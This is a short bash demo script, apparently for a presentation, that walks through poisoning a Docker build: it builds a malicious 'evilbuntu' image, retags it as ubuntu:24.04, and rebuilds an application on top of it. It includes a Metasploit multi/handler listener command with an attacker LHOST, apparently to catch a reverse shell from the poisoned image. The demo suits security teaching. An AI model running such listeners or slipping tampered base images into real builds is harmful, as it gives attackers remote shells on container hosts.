#!/bin/bash

########################
# include the magic
########################
. /vagrant/tools/demo-magic.sh

# hide the evidence
clear

# Commands here

# Build initial application
p "REMINDER: msfconsole -x \"use exploit/multi/handler; set LHOST 10.10.78.10; set ExitOnSession false; run -j\""
pe "cd /vagrant/demos/evilbuntu"
pe "less app.Dockerfile"
pe "less application.sh"
pe "docker build -t application -f app.Dockerfile ."
pe "docker run --rm -it application"

# Build evilbuntu
pe "docker build -t evilbuntu -f evilbuntu.Dockerfile ."
pe "less evilbuntu.Dockerfile"
pe "less manager.sh"
pe "docker run --rm -it evilbuntu bash"
pe "docker image ls"
pe "docker tag evilbuntu:latest ubuntu:24.04"
pe "docker image ls"

# Rebuild application
pe "docker build -t application -f app.Dockerfile ."
pe "dive application"
pe "docker run --rm -it application"